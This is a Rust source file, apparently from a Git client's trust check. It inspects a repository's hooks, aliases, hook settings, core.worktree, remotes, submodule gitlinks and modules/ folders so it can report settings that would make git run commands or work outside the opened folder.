        .rev()
        .find(|e| e.key.eq_ignore_ascii_case("core.hookspath") && !e.value.trim().is_empty())
    else {
        return Some(dirs.common_dir.join("hooks"));
    };
    if set.scope == "local" || set.scope == "worktree" {
        return None;
    }
    // `:(optional)` only says the folder may be missing (Git 2.52).
    let value = set.value.strip_prefix(":(optional)").unwrap_or(&set.value);
    let path = Path::new(value);
    if value.starts_with('~')
        || value.starts_with("%(prefix)")
        || path.has_root()
        || path.is_absolute()
    {
        return None;
    }
    Some(working_tree.unwrap_or(&dirs.git_dir).join(path))
}

/// Whether git, with this effective `help.autoCorrect` (its last value in any scope: the user's
/// global one counts), runs the command it guesses.
fn autocorrect_runs(entries: &[Entry]) -> bool {
    entries
        .iter()
        .rev()
        .find(|e| e.key.eq_ignore_ascii_case("help.autocorrect"))
        // Written without `=`, git reads it as true: it runs the guess.
        .is_some_and(|e| e.bare || crate::trust_keys::autocorrect_runs_the_guess(&e.value))
}

/// The places among `entries` of what a merge strategy they name starts
/// ([`crate::ops::commands_ahead::started_by_a_strategy`]). Almost always none is named.
fn started_by_a_strategy(entries: &[Entry]) -> std::collections::BTreeSet<usize> {
    if !entries
        .iter()
        .any(|e| e.key.eq_ignore_ascii_case("pull.twohead"))
    {
        return Default::default();
    }
    let settings: Vec<(&str, &str)> = entries.iter().map(|e| (&e.key[..], &e.value[..])).collect();
    crate::ops::commands_ahead::started_by_a_strategy(&settings)
}

/// Whether `entry` defines an alias (`alias.<name>`, or `alias.<name>.command`), with a command.
fn is_alias(entry: &Entry) -> bool {
    entry
        .key
        .get(..6)
        .is_some_and(|section| section.eq_ignore_ascii_case("alias."))
        && !entry.value.trim().is_empty()
}

/// The submodules of the working tree at `dir` (Git folders `dirs`) checked out: the folders
/// `.gitmodules` lists (`paths`) and the gitlinks of the index, inside the working tree, with a `.git`.
/// An index that is not a file CtrlGit reads without waiting is said not read (`found`).
fn checked_out_submodules(
    dir: &Path,
    dirs: &GitDirs,
    mut paths: Vec<PathBuf>,
    objects: Objects,
    named: &dyn Fn(&str) -> String,
    found: &mut Vec<RepoCommand>,
) -> Vec<PathBuf> {
    match index_gitlinks(dir, dirs, objects) {
        Some(gitlinks) => paths.extend(gitlinks),
        None => found.push(RepoCommand {
            source: named("index"),
            command: "(could not be read: its gitlinks are submodules a fetch goes into)"
                .to_string(),
            kind: CommandKind::Runs,
        }),
    }
    let mut seen = HashSet::new();
    paths
        .into_iter()
        // Inside this working tree (a path from `.gitmodules` is the repository's to choose),
        // and checked out: its `.git` is there.
        .filter(|path| stays_inside(path))
        .filter(|path| seen.insert(path.clone()))
        .map(|path| dir.join(path))
        .filter(|sub| is_a_repository(sub))
        .collect()
}

/// Whether the folder `sub` of a submodule has a `.git`; one that leads through `/proc` may be
/// there for git and not for CtrlGit.
pub(crate) fn is_a_repository(sub: &Path) -> bool {
    let dot_git = sub.join(".git");
    dot_git.exists() || crate::git::gitdir::leads_through_proc(&dot_git)
}

/// `bytes`, a path as git keeps it, for the system; `None` for one it cannot name (on Windows,
/// one that is not UTF-8: git opens it under another name).
fn path_of(bytes: &[u8]) -> Option<PathBuf> {
    gix::path::from_byte_slice(bytes)
        .ok()
        .map(Path::to_path_buf)
}

/// Whether `path`, relative to a working tree, stays in it.
fn stays_inside(path: &Path) -> bool {
    !path.components().any(|part| {
        matches!(
            part,
            std::path::Component::ParentDir
                | std::path::Component::RootDir
                | std::path::Component::Prefix(_)
        )
    })
}

/// How a repository's objects may be read by the check.
#[derive(Debug, Clone, Copy)]
pub(crate) struct Objects {
    /// They are SHA-1: gix is built for SHA-1 only.
    pub(crate) sha1: bool,
    /// Some may be missing, and a git that needs one asks a remote for it (a partial clone).
    pub(crate) partial: bool,
}

/// What an entry of the index is, from its mode, as git tells them apart: by the type alone, not
/// by the permissions beside it.
fn is_gitlink(mode: u32) -> bool {
    mode & 0o170_000 == 0o160_000
}

/// Whether an entry of the index is a folder outside a sparse checkout's cone, kept as one entry
/// for its tree (a sparse index).
fn is_folder_entry(mode: u32) -> bool {
    mode & 0o170_000 == 0o040_000
}

/// The paths of the gitlinks of the index of the working tree at `dir` (any stage), byte for
/// byte, read in process; with `git ls-files --stage --sparse` when gix does not read it, or the
/// repository's objects are not SHA-1. Those in a folder a sparse index keeps as one entry count
/// too when the folder is on disk ([`gitlinks_in_folders`]).
///
/// `None`, said not read, when an index or a shared index (`sharedindex.*`, of a split index) is
/// there but is not a regular file: opened, a FIFO would be waited on for good; when the Git
/// folder cannot be listed, so that one may be there; and for a path
/// git never writes there, one that leaves the working tree or that the system cannot name.
/// Nothing for a repository without an index. One listing of the Git folder and a read of the
/// index; never a transport: git is not asked for what it could download.
pub(crate) fn index_gitlinks(dir: &Path, dirs: &GitDirs, objects: Objects) -> Option<Vec<PathBuf>> {
    let index = dirs.git_dir.join("index");
    // A link through `/proc` is another file for git.
    let regular = |path: &Path| {
        std::fs::metadata(path).is_ok_and(|meta| meta.is_file()) && !link_through_proc(path)
    };
    match std::fs::symlink_metadata(&index) {
        Err(_) => return Some(Vec::new()),
        Ok(_) if !regular(&index) => return None,
        Ok(_) => {}
    }
    let mut shared_are_files = true;
    let whole = list_folder(&dirs.git_dir, |entry, _| {
        if entry
            .file_name()
            .to_string_lossy()
            .starts_with("sharedindex.")
        {
            shared_are_files &= regular(&entry.path());
        }
    });
    if !whole || !shared_are_files {
        return None;
    }
    let mut gitlinks = Vec::new();
    // The folders kept as one entry, with their tree when gix can read it.
    let mut folders: Vec<(PathBuf, Option<gix::ObjectId>)> = Vec::new();
    let read = objects
        .sha1
        .then(|| {
            gix::index::File::at(
                &index,
                gix::hash::Kind::Sha1,
                true,
                gix::index::decode::Options::default(),
            )
            .ok()
        })
        .flatten();
    if let Some(file) = read {
        for entry in file.entries() {
            let mode = entry.mode.bits();
            if is_gitlink(mode) {
                gitlinks.push(path_of(entry.path(&file))?);
            } else if is_folder_entry(mode) {
                folders.push((path_of(entry.path(&file))?, Some(entry.id)));
            }
        }
    } else {
        for line in list_index(dir, dirs, &index, objects.partial)?.split(|byte| *byte == 0) {
            // `<mode> <object> <stage>\t<path>`.
            let Some(tab) = line.iter().position(|byte| *byte == b'\t') else {
                continue;
            };
            let mut info = std::str::from_utf8(&line[..tab]).ok()?.split(' ');
            let mode = u32::from_str_radix(info.next()?, 8).ok()?;
            if is_gitlink(mode) {
                gitlinks.push(path_of(&line[tab + 1..])?);
            } else if is_folder_entry(mode) {
                let tree = objects
                    .sha1
                    .then(|| gix::ObjectId::from_hex(info.next()?.as_bytes()).ok())
                    .flatten();
                folders.push((path_of(&line[tab + 1..])?, tree));
            }
        }
    }
    if gitlinks
        .iter()
        .chain(folders.iter().map(|(folder, _)| folder))
        .any(|path| !stays_inside(path))
    {
        return None;
    }
    // Most sparse checkouts have none of them on disk: nothing more is read then.
    folders.retain(|(folder, _)| dir.join(folder).is_dir());
    if !folders.is_empty() {
        gitlinks.extend(gitlinks_in_folders(dir, dirs, folders)?);
    }
    Some(gitlinks)
}

/// Given to the git that lists an index: found on disk, a folder of a sparse index is expanded as
/// soon as git reads the index, unless files outside the cone are to be expected.
const LISTED_AS_IT_IS: [&str; 2] = ["-c", "sparse.expectFilesOutsideOfPatterns=true"];

/// The index of the working tree at `dir` as git lists it, the folders of a sparse index as they
/// are: expanded, git would read their trees, and download those a partial clone lacks. `None`
/// when git does not list it. A git without `--sparse` (older than 2.36) lists an index that is
/// not sparse the same way; a sparse one it expands, which only a `partial` clone must not.
fn list_index(dir: &Path, dirs: &GitDirs, index: &Path, partial: bool) -> Option<Vec<u8>> {
    let git_dir = git_dir_argument(dirs);
    let listed = |args: &[&str]| {
        crate::git::exec::git_exec_bytes_within(
            dir,
            &[
                &LISTED_AS_IT_IS[..],
                &[git_dir.as_str(), "ls-files", "--stage", "-z"],
                args,
            ]
            .concat(),
            READ_TIMEOUT,
        )
        .ok()
    };
    listed(&["--sparse"]).or_else(|| {
        // The signature of the extension that says an index is sparse.
        let may_be_sparse = || {
            crate::git::gitdir::regular_bytes(index).map_or(true, |bytes| {
                bytes.windows(4).any(|signature| signature == b"sdir")
            })
        };
        (!partial || !may_be_sparse())
            .then(|| listed(&[]))
            .flatten()
    })
}

/// How many folders [`nested_repositories_in`] looks at, at most.
const MAX_FOLDERS_LOOKED_AT: usize = 200_000;

/// The gitlinks in the folders of `dir` a sparse index keeps as one entry (`folders`, on disk,
/// with the tree of each when it is known): from the tree, looking only into the folders that
/// are on disk, as only there a nested repository can be. A tree that is not there (a partial
/// clone may lack those outside the cone), or is not what its name says, is not asked for: every
/// repository found in the folder counts instead. `None`, not read, past [`READ_TIMEOUT`] (a
/// FIFO among the objects) or [`MAX_FOLDERS_LOOKED_AT`].
fn gitlinks_in_folders(
    dir: &Path,
    dirs: &GitDirs,
    folders: Vec<(PathBuf, Option<gix::ObjectId>)>,
) -> Option<Vec<PathBuf>> {
    let (dir, git_dir) = (dir.to_path_buf(), dirs.git_dir.clone());
    let (answer, read) = std::sync::mpsc::channel();
    std::thread::Builder::new()
        .name("ctrlgit-trust-trees".into())
        .spawn(move || {
            let repo = gix::open_opts(
                &git_dir,
                gix::open::Options::isolated().open_path_as_is(true),
            )
            .ok();
            let mut gitlinks = Vec::new();
            let mut looked_at = 0;
            let mut to_read = folders;
            let whole = loop {
                let Some((folder, tree)) = to_read.pop() else {
                    break true;
                };
                let entries = tree
                    .zip(repo.as_ref())
                    .and_then(|(tree, repo)| tree_entries(repo, tree));
                let Some(entries) = entries else {
                    if nested_repositories_in(&dir, folder, &mut looked_at, &mut gitlinks) {
                        continue;
                    }
                    break false;
                };
                let mut named = true;
                for (name, mode, id) in entries {
                    let path = match path_of(&name).filter(|name| stays_inside(name)) {
                        Some(name) => folder.join(name),
                        None => {
                            named = false;
                            break;
                        }
                    };
                    if mode.is_commit() {
                        gitlinks.push(path);
                    } else if mode.is_tree() && dir.join(&path).is_dir() {
                        to_read.push((path, Some(id)));
                    }
                }
                if !named {
                    break false;
                }
            };
            let _ = answer.send(whole.then_some(gitlinks));
        })
        .ok()?;
    read.recv_timeout(READ_TIMEOUT).ok().flatten()
}

/// The folders and gitlinks of `tree`, `None` when it is not there or its content is not what its
/// name says: another copy of the object may be the one git reads.
fn tree_entries(
    repo: &gix::Repository,
    tree: gix::ObjectId,
) -> Option<Vec<(Vec<u8>, gix::objs::tree::EntryMode, gix::ObjectId)>> {
    let object = repo.find_object(tree).ok()?;
    gix::objs::Data::new(&object.data, object.kind, gix::hash::Kind::Sha1)
        .verify_checksum(&tree)
        .ok()?;
    let mut entries = Vec::new();
    for entry in object.try_into_tree().ok()?.iter() {
        let entry = entry.ok()?;
        if entry.mode().is_commit() || entry.mode().is_tree() {
            entries.push((entry.filename().to_vec(), entry.mode(), entry.object_id()));
        }
    }
    Some(entries)
}

/// Adds to `found` the folders with a `.git` in `folder` of the working tree `dir`, at any depth,
/// links followed as git follows them (each folder once). `false` when there are more than
/// [`MAX_FOLDERS_LOOKED_AT`] folders to look at, or one cannot be listed. One listing per folder.
fn nested_repositories_in(
    dir: &Path,
    folder: PathBuf,
    looked_at: &mut usize,
    found: &mut Vec<PathBuf>,
) -> bool {
    let mut linked = HashSet::new();
    let mut to_look = vec![folder];
    while let Some(folder) = to_look.pop() {
        *looked_at += 1;
        if *looked_at > MAX_FOLDERS_LOOKED_AT {
            return false;
        }
        let whole = list_folder(&dir.join(&folder), |entry, kind| {
            let path = folder.join(entry.file_name());
            if entry.file_name() == ".git" {
                found.push(folder.clone());
            } else if kind.is_dir() {
                to_look.push(path);
            } else if kind.is_symlink()
                && let Ok(leads_to) = std::fs::canonicalize(entry.path())
                && leads_to.is_dir()
                && linked.insert(leads_to)
            {
                to_look.push(path);
            }
        });
        if !whole {
            return false;
        }
    }
    true
}

/// The Git folders under the folders `modules` (`modules/` of a Git folder, where git keeps its
/// submodules': `modules/<name>`; a name may hold `/`, so a folder there that is no Git folder is
/// looked into): a folder that is one, or may be (its `commondir` not read), is not looked into
/// further (its own `modules/` is its own). At most [`MAX_MODULES_DEPTH`] folders deep, and
/// [`MAX_MODULES_LOOKED_AT`] folders in all for the whole check: past that the rest is said not
/// read (`found`). One listing per folder and a few `stat`s per folder found.
fn module_git_folders(
    opened: &Opened<'_>,
    dirs: &GitDirs,
    modules: &[PathBuf],
    named: &dyn Fn(&str) -> String,
    found: &mut Vec<RepoCommand>,
) -> Vec<PathBuf> {
    let checked_out = crate::git::gitdir::CheckedOut::new(dirs, [opened.top]);
    let mut git_folders = Vec::new();
    let mut too_deep = false;
    let mut to_look: Vec<(PathBuf, usize)> = modules.iter().map(|m| (m.clone(), 0)).collect();
    while let Some((folder, depth)) = to_look.pop() {
        let mut entries: Vec<PathBuf> = Vec::new();
        let whole = list_folder(&folder, |entry, kind| {
            // Links followed, as git follows them; one through `/proc` leads git elsewhere, also
            // when there is nothing there for CtrlGit.
            let path = entry.path();
            if std::fs::metadata(&path).map_or_else(|_| kind.is_symlink(), |meta| meta.is_dir())
                || link_through_proc(&path)
            {
                entries.push(path);
            }
        });
        if !whole {
            found.push(RepoCommand {
                source: named("modules"),
                command: "(could not be read: a folder there cannot be listed)".to_string(),
                kind: CommandKind::Runs,
            });
        }
        entries.sort();
        for entry in entries.into_iter().rev() {
            if opened.folders_looked_at.fetch_add(1, Ordering::Relaxed) >= MAX_MODULES_LOOKED_AT {
                found.push(RepoCommand {
                    source: named("modules"),
                    command: format!(
                        "(could not be read: more than {MAX_MODULES_LOOKED_AT} folders under modules/)"
                    ),
                    kind: CommandKind::Runs,
                });
                return git_folders;
            }
            if std::fs::read_link(&entry).is_ok() && checked_out.changes(&entry) {
                found.push(RepoCommand {
                    source: named("modules"),
                    command: format!(
                        "{} (could not be read: {A_CHECKOUT_CHANGES})",
                        entry.file_name().unwrap_or_default().to_string_lossy()
                    ),
                    kind: CommandKind::Runs,
                });
            }
            // `git_folder_alone` says one through `/proc` not read.
            // One that is no Git folder now but has the files of one may be one later, with what
            // a checkout brings: said not read too.
            let may_become_one = || {
                ["HEAD", "commondir"].iter().any(|file| {
                    std::fs::symlink_metadata(entry.join(file)).is_ok_and(|m| !m.is_dir())
                })
            };
            if link_through_proc(&entry)
                || crate::git::exec::git_directory(&entry) != Some(false)
                || may_become_one()
            {
                git_folders.push(entry);
            } else if depth + 1 < MAX_MODULES_DEPTH {
                to_look.push((entry, depth + 1));
            } else {
                too_deep = true;
            }
        }
    }
    if too_deep {
        found.push(RepoCommand {
            source: named("modules"),
            command: format!(
                "(could not be read: folders more than {MAX_MODULES_DEPTH} deep under modules/)"
            ),
            kind: CommandKind::Runs,
        });
    }
    git_folders.sort();
    git_folders.dedup();
    git_folders
}

/// Whether `path` is a link the system follows through `/proc`. One `readlink` for a path that is
/// none.
fn link_through_proc(path: &Path) -> bool {
    std::fs::read_link(path).is_ok() && crate::git::gitdir::leads_through_proc(path)
}

/// How many folders deep [`module_git_folders`] looks under `modules/` (a submodule's name with
/// that many `/`); deeper ones are said not read.
const MAX_MODULES_DEPTH: usize = 16;

/// How many folders under `modules/` [`module_git_folders`] looks at, at most, in one check.
const MAX_MODULES_LOOKED_AT: usize = 4096;

/// The repository's own `core.worktree` (its settings, a worktree's `config.worktree`), when it
/// takes git's working tree out of `dir`, the folder opened (code review 2026-11-26, C3): git
/// then checks the branch's files out there (a login script in the user's home) and a discard
/// deletes files there, while CtrlGit shows `dir`. Relative to the Git folder, as git reads it
/// (git changes into the Git folder, then into the value). Every value of its own counts, not
/// only the last: git reads `core.worktree` from the settings file itself, not from the files
/// it includes, so the last value of the listing may not be git's. A linked worktree takes it
/// only from its `config.worktree` (git leaves the shared one's out there). The one git writes
/// for a submodule (`../../../<path>` in `.git/modules/<name>/config`) leads back to `dir`, and
/// is not counted. A value that leads nowhere is counted too: not read is not safe.
fn working_tree_elsewhere(dir: &Path, entries: &[Entry]) -> Option<RepoCommand> {
    let dirs = crate::git::gitdir::resolve_git_dirs(dir)?;
    let linked = dirs.git_dir != dirs.common_dir;
    let opened = std::fs::canonicalize(dir).ok()?;
    entries
        .iter()
        .filter(|e| e.scope == "worktree" || (e.scope == "local" && !linked))
        .filter(|e| e.key.eq_ignore_ascii_case("core.worktree") && !e.value.is_empty())
        .find_map(|entry| {
            let set = PathBuf::from(&entry.value);
            let set = if set.is_absolute() {
                set
            } else {
                dirs.git_dir.join(set)
            };
            // Through `/proc`, the folder opened for CtrlGit can be another one for git.
            let reached = if crate::git::gitdir::leads_through_proc(&set) {
                None
            } else {
                reached(&set)
            };
            if reached.as_deref() == Some(opened.as_path()) {
                return None;
            }
            let shown = reached.map_or_else(|| set.clone(), |path| dunce_canonical(&path));
            // CtrlGit's words and the folder first, the repository's value last: a line too long
            // to show is cut at its end, which must never be where Git works (Windows
            // verification of 2026-12-02: a long value hid it).
            Some(RepoCommand {
                source: entry.key.clone(),
                command: format!(
                    "Git checks this repository's files out and discards them in {}, not in the folder opened (set to {})",
                    shown.display(),
                    entry.value
                ),
                kind: CommandKind::WorkingTreeElsewhere,
            })
        })
}

/// Whether the Git folder `repository`, read without its working tree, has a `core.worktree` that
/// is not the folder of a submodule a checkout deleted: a folder git cannot enter, or one that
/// leads nowhere and not inside the repository opened (nor the main working tree, when that is a
/// linked worktree, whose `modules/` are read too), in a Git folder, or through a link. git alone refuses such a folder ("cannot chdir to"), so it is said not read.
fn working_tree_gone_elsewhere(
    opened: &Opened<'_>,
    repository: &ToRead,
    entries: &[Entry],
) -> bool {
    let main_tree = opened
        .common_dir
        .filter(|common| common.file_name().is_some_and(|name| name == ".git"))
        .and_then(Path::parent);
    let git_folders = opened.common_dir.and_then(reached);
    let inside = [Some(opened.top), main_tree]
        .into_iter()
        .flatten()
        .filter_map(reached)
        .collect::<Vec<_>>();
    entries
        .iter()
        .filter(|e| e.scope == "local" || e.scope == "worktree")
        .filter(|e| e.key.eq_ignore_ascii_case("core.worktree"))
        .any(|e| {
            if e.value.is_empty() {
                return true;
            }
            // Joined, an absolute value stands for itself.
            let set = repository.canonical_git_dir.join(&e.value);
            if crate::git::gitdir::leads_through_proc(&set) {
                return true;
            }
            if let Some(path) = reached(&set).filter(|path| path.is_dir()) {
                // Found only by one who may enter it.
                return std::fs::metadata(path.join(".")).is_err();
            }
            // The part of it that is there, its links followed, then the names that are not: a
            // `..` after those leads anywhere.
            let mut missing = Vec::new();
            let mut at = set.as_path();
            let there = loop {
                if let Some(there) = reached(at) {
                    break there;
                }
                let (Some(name), Some(parent)) = (at.file_name(), at.parent()) else {
                    return true;
                };
                // A link that leads nowhere is no missing name: what it names may be anywhere.
                if std::fs::symlink_metadata(at).is_ok() {
                    return true;
                }
                missing.push(name);
                at = parent;
            };
            let leads_to = missing
                .iter()
                .rev()
                .fold(there, |path, name| path.join(name));
            !inside.iter().any(|tree| leads_to.starts_with(tree))
                || git_folders
                    .as_ref()
                    .is_some_and(|folder| leads_to.starts_with(folder))
        })
}

/// The remotes the settings define, in every scope: a push destination that names none of
/// them is a URL to git. As git decides: a name is a remote only when its `url` is set (the last
/// value not emptied; git's `valid_remote`) or its `vcs` (git then runs `git remote-<vcs>`, never
/// a push to a folder); any other key (`remote.<name>.prune`) makes none, and a name with only
/// such a key is still a URL (counter-review of the follow-up of phase 1:
/// `remote.vendor.git.prune` hid `branch.main.remote = vendor.git`). git ignores every key of a
/// name that starts with `/` ("config remote shorthand cannot begin with '/'").
fn remotes_defined(entries: &[Entry]) -> Vec<String> {
    // Per name: its url set, its vcs set.
    let mut names: Vec<(String, bool, bool)> = Vec::new();
    for entry in entries {
        let Some((name, field)) = entry
            .key
            .strip_prefix("remote.")
            .and_then(|rest| rest.rsplit_once('.'))
        else {
            continue;
        };
        if (field != "url" && field != "vcs") || name.starts_with('/') {
            continue;
        }
        let at = match names.iter().position(|(known, _, _)| known == name) {
            Some(at) => at,
            None => {
                names.push((name.to_string(), false, false));
                names.len() - 1
            }
        };
        let set = !entry.value.trim().is_empty();
        if field == "url" {
            names[at].1 = set;
        } else if set {
            names[at].2 = true;
        }
    }
    names
        .into_iter()
        .filter(|(_, url, vcs)| *url || *vcs)
        .map(|(name, _, _)| name)
        .collect()
}

/// The files of `branches/` and `remotes/` in the Git folder `common_dir`, each a remote git
/// still reads: its source names the file, its command is the file's first line (the URL). Each
/// read as a small regular file (`contained::read_small_file`): one that is not (a FIFO, a link
/// to a device, over 1 MiB) or cannot be read counts as not read, never waited on nor read
/// without end (code review 2026-12-01, M3).
fn legacy_remote_files(common_dir: &Path) -> Vec<RepoCommand> {
    let mut found = Vec::new();
    for folder in ["branches", "remotes"] {
        let mut files: Vec<RepoCommand> = Vec::new();
        let whole = list_folder(&common_dir.join(folder), |entry, kind| {
            if kind.is_dir() {
                return;
            }
            let read = || {
                crate::contained::read_small_file(
                    &entry.path(),
                    crate::git::gitdir::SMALL_FILE_LIMIT,
                )
            };
            // A link through `/proc` is another file for git: its remote is not this one.
            let first = match (!link_through_proc(&entry.path())).then(read) {
                Some(Ok(text)) => String::from_utf8_lossy(&text)
                    .lines()
                    .map(str::trim)
                    .find(|line| !line.is_empty())
                    .unwrap_or_default()
                    .to_string(),
                _ => "(could not be read)".to_string(),
            };
            files.push(RepoCommand {
                source: format!(
                    "remote file {folder}/{}",
                    entry.file_name().to_string_lossy()
                ),
                command: first,
                kind: CommandKind::Runs,
            });
        });
        if !whole {
            files.push(RepoCommand {
                source: format!("remote files {folder}/"),
                command: "(could not be read: the folder cannot be listed)".to_string(),
                kind: CommandKind::Runs,
            });
        }
        files.sort_by(|a, b| a.source.cmp(&b.source));
        found.extend(files);
    }
    found
}

/// Whether the settings file at `path` sets anything: a line that is not blank, a comment or a
/// section header alone. Read as a small regular file (`contained::read_small_file`): a file
/// there that is not one (a FIFO, a link to a device, over 1 MiB) or cannot be read counts as
/// setting something, never waited on nor read without end (code review 2026-12-01, M3).
pub(crate) fn has_settings(path: &Path) -> bool {
    let bytes = match crate::contained::read_small_file(path, crate::git::gitdir::SMALL_FILE_LIMIT)
    {
        Ok(bytes) => bytes,
        Err(crate::contained::Refusal::Missing) => return false,
        Err(_) => return true,
    };
    String::from_utf8_lossy(&bytes).lines().any(|line| {
        let line = line.trim();
        let after_section = match line.strip_prefix('[') {
            Some(rest) => rest.split_once(']').map_or("", |(_, after)| after.trim()),
            None => line,
        };
        !after_section.is_empty()
            && !after_section.starts_with('#')
            && !after_section.starts_with(';')
    })
}

/// The paths of the submodules `.gitmodules` lists in the working tree at `dir`, asked alone, byte
/// for byte; none when git cannot parse it, `None` when git does not answer (a link to git's own
/// output, which it waits on for good). Runs nothing of the repository's: `git config --file`
/// reads one file.
fn submodule_paths(dir: &Path) -> Option<Vec<PathBuf>> {
    if !dir.join(".gitmodules").is_file() {
        return Some(Vec::new());
    }
    let (_, listing) = crate::git::exec::git_exec_stdin_within(
        dir,
        &[
            "config",
            "--file",
            ".gitmodules",
            "-z",
            "--get-regexp",
            r"^submodule\..*\.path$",
        ],
        Vec::new(),
        crate::trust_batch::READ_TIMEOUT,
    )
    .ok()?;
    Some(
        listing
            .split(|byte| *byte == 0)
            .filter_map(|item| {
                let at = item.iter().position(|byte| *byte == b'\n')?;
                path_of(&item[at + 1..])
            })
            .filter(|path| !path.as_os_str().is_empty())
            .collect(),
    )
}

/// A setting git lists.
#[derive(Clone)]
pub(crate) struct Entry {
    pub(crate) scope: String,
    pub(crate) key: String,
    value: String,
    /// Written without `=` (`[hook "x"] enabled`): true for git, unlike an empty value.
    bare: bool,
}

impl Entry {
    /// A setting of the repository's own (scope `local`).
    pub(crate) fn own(key: &str, value: &str, bare: bool) -> Self {
        Entry {
            scope: "local".to_string(),
            key: key.to_string(),
            value: value.to_string(),
            bare,
        }
    }
}

/// `git config --list --show-scope -z`: `scope NUL key LF value NUL`, or `scope NUL key NUL`
/// for a key without a value.
pub(crate) fn parse_scoped_listing(bytes: &[u8]) -> Vec<Entry> {
    let text = String::from_utf8_lossy(bytes);
    let mut parts = text.split('\0');
    let mut entries = Vec::new();
    while let (Some(scope), Some(item)) = (parts.next(), parts.next()) {
        if scope.is_empty() {
            break;
        }
        let (key, value, bare) = match item.split_once('\n') {
            Some((key, value)) => (key, value, false),
            None => (item, "", true),
        };
        entries.push(Entry {
            scope: scope.to_string(),
            key: key.to_string(),
            value: value.to_string(),
            bare,
        });
    }
    entries
}

/// The hooks set in the settings whose command is not the repository's (the user's global
/// settings, the system's) but that the repository sets off (code review 2026-11-25, phase 1,
/// left open; Matteo's choice of 2026-11-26): by an event of its own (`hook.<name>.event`,
/// named by that key), or by turning on again what the user's settings turn off — the hook
/// (`hook.<name>.enabled=true` over their `false`) or, with Git 2.56, its event
/// (`hook.<event>.enabled=true`), named by the key that turns it on (code review 2026-11-26,
/// B12). A command the repository sets itself is listed as `hook.<name>.command` already. As
/// git reads them: the command is the last value (none, or an empty one, runs nothing); an
/// empty `event` clears the events listed before it; the last `hook.<name>.enabled` that is
/// false turns the hook off.
fn hooks_set_off_here(entries: &[Entry]) -> Vec<RepoCommand> {
    // `hook.<name>.event`: the section and the key are lower case in git's listing, the name
    // as written.
    let hook_name = |key: &str, field: &str| -> Option<String> {
        let rest = key.strip_prefix("hook.")?;
        let name = rest.strip_suffix(field)?.strip_suffix('.')?;
        (!name.is_empty()).then(|| name.to_string())
    };
    let own = |e: &Entry| e.scope == "local" || e.scope == "worktree";
    let named = |name: &str, field: &str| -> Vec<&Entry> {
        entries
            .iter()
            .filter(|e| hook_name(&e.key, field).as_deref() == Some(name))
            .collect()
    };
    // The repository's own `hook.<name>.enabled` that turns on what the user's settings turn
    // off: the last one is its own and on, the last of the others is off.
    let turned_on_here = |name: &str| -> Option<&Entry> {
        let enabled = named(name, "enabled");
        enabled.last().copied().filter(|last| {
            own(last)
                && !is_false(last)
                && enabled
                    .iter()
                    .rev()
                    .find(|e| !own(e))
                    .is_some_and(|theirs| is_false(theirs))
        })
    };
    let mut names: Vec<String> = Vec::new();
    for entry in entries {
        if let Some(name) = hook_name(&entry.key, "command")
            && !names.contains(&name)
        {
            names.push(name);
        }
    }
    let mut found: Vec<RepoCommand> = Vec::new();
    for name in names {
        let Some(command) = named(&name, "command").last().copied() else {
            continue;
        };
        if own(command) || command.value.trim().is_empty() {
            continue;
        }
        // The events git keeps: an empty value clears those before it.
        let mut events: Vec<&Entry> = Vec::new();
        for event in named(&name, "event") {
            if event.value.trim().is_empty() {
                events.clear();
            } else {
                events.push(event);
            }
        }
        if events.is_empty()
            || named(&name, "enabled")
                .last()
                .is_some_and(|last| is_false(last))
        {
            continue;
        }
        let set_off_by = events
            .iter()
            .copied()
            .find(|e| own(e))
            .or_else(|| turned_on_here(&name))
            .or_else(|| {
                events
                    .iter()
                    .find_map(|event| turned_on_here(event.value.trim()))
            });
        if let Some(set_off_by) = set_off_by {
            found.push(RepoCommand {
                source: set_off_by.key.clone(),
                command: command.value.clone(),
                kind: CommandKind::Runs,
            });
        }
    }
    found
}

/// Whether git reads the boolean setting `entry` as false: `false`, `no`, `off`, an empty value
/// (`key =`, unlike `key` alone), or a number that is zero in any base, with or without a unit
/// (`0`, `0x0`, `00`, `0k`).
fn is_false(entry: &Entry) -> bool {
    if entry.bare {
        return false;
    }
    let value = entry.value.to_ascii_lowercase();
    if matches!(value.as_str(), "false" | "no" | "off" | "") {
        return true;
    }
    let number = value.trim_start();
    let number = number.strip_prefix(['-', '+']).unwrap_or(number);
    let (digits, unit) = match number.strip_prefix("0x") {
        Some(hex) => hex.split_at(
            hex.find(|c: char| !c.is_ascii_hexdigit())
                .unwrap_or(hex.len()),
        ),
        None => number.split_at(
            number
                .find(|c: char| !c.is_ascii_digit())
                .unwrap_or(number.len()),
        ),
    };
    !digits.is_empty() && digits.bytes().all(|b| b == b'0') && matches!(unit, "" | "k" | "m" | "g")
}

// Whether git runs `value` as a command for the setting `key` (`section.name` or
// `section.subsection.name`): the table of every key that does (`crate::trust_keys`).
#[cfg(test)]
use crate::trust_keys::runs_a_command;
use crate::trust_keys::runs_a_command_in;

/// The hooks git runs, by name (githooks(5)). A file with another name in the hooks folder (a
/// `pre-commit.bak`, a `README`, husky 4's `husky.sh`) is never run by git.
pub(crate) const HOOK_NAMES: &[&str] = &[
    "applypatch-msg",
    "pre-applypatch",
    "post-applypatch",
    "pre-commit",
    "pre-merge-commit",
    "prepare-commit-msg",
    "commit-msg",
    "post-commit",
    "pre-rebase",
    "post-checkout",
    "post-merge",
    "pre-push",
    "pre-receive",
    "update",
    "proc-receive",
    "post-receive",
    "post-update",
    "reference-transaction",
    "push-to-checkout",
    "pre-auto-gc",
    "post-rewrite",
    "sendemail-validate",
    "fsmonitor-watchman",
    "p4-changelist",
    "p4-prepare-changelist",
    "p4-post-changelist",
    "p4-pre-submit",
    "post-index-change",
];

/// Whether git runs the file `name` of the hooks folder: a hook's name, or on Windows also that
/// name with `.exe`, which Git for Windows tries when the plain name is missing. On Windows and
/// macOS without case, as `same_path` compares paths: NTFS and APFS open
/// `hooks/POST-INDEX-CHANGE` when git asks for `post-index-change` (code review 2026-12-01, M6).
pub(crate) fn is_hook_name(name: &str) -> bool {
    HOOK_NAMES.contains(&hook_name(name).as_str())
}

/// The hook `name` (a file of the hooks folder) runs as: without `.exe` on Windows, in lower
/// case where the file system ignores case.
fn hook_name(name: &str) -> String {
    let folds_case = cfg!(any(windows, target_os = "macos"));
    let name = if folds_case {
        name.to_ascii_lowercase()
    } else {
        name.to_string()
    };
    match name.strip_suffix(".exe") {
        Some(plain) if cfg!(windows) => plain.to_string(),
        _ => name,
    }
}

/// The most of a hook [`hooks_in`] reads to compare it with Git LFS's and the template's: a
/// larger one is neither, and counts.
const MAX_HOOK_READ: u64 = 16 << 20;

